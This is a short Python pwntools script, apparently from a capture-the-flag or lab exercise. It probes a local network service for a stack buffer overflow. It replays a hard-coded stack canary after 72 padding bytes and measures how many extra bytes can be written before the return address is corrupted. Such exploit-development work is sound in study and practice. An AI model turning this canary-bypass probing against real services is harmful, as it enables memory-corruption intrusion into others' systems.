#!/usr/bin/env python3
from pwn import *
context.log_level="error"
H,P,OFF="127.0.0.1",4243,72
PROMPT=b"gotten into: "; RECV=b"Input received"
CANARY=0x0a06cb0ac4f9cd00
def oracle(payload):
    try: r=remote(H,P)
    except: return "NOCONN"
    try:
        r.recvuntil(PROMPT, timeout=3)
        r.send(payload)
        r.recvuntil(RECV, timeout=3)
        r.recvuntil(PROMPT, timeout=3)
        return "ALIVE"
    except EOFError: return "CRASH"
    except PwnlibException: return "HANG"
    except Exception: return "ERR"
    finally:
        try: r.close()
        except: pass
# with correct canary, how far can we write before RIP crash?
base = b"A"*OFF + p64(CANARY)
print("[*] canary replayed, 0 extra :", oracle(base))
for n in range(0,25):
    print("   +%2d bytes after canary -> %s"%(n, oracle(base+b"B"*n)))
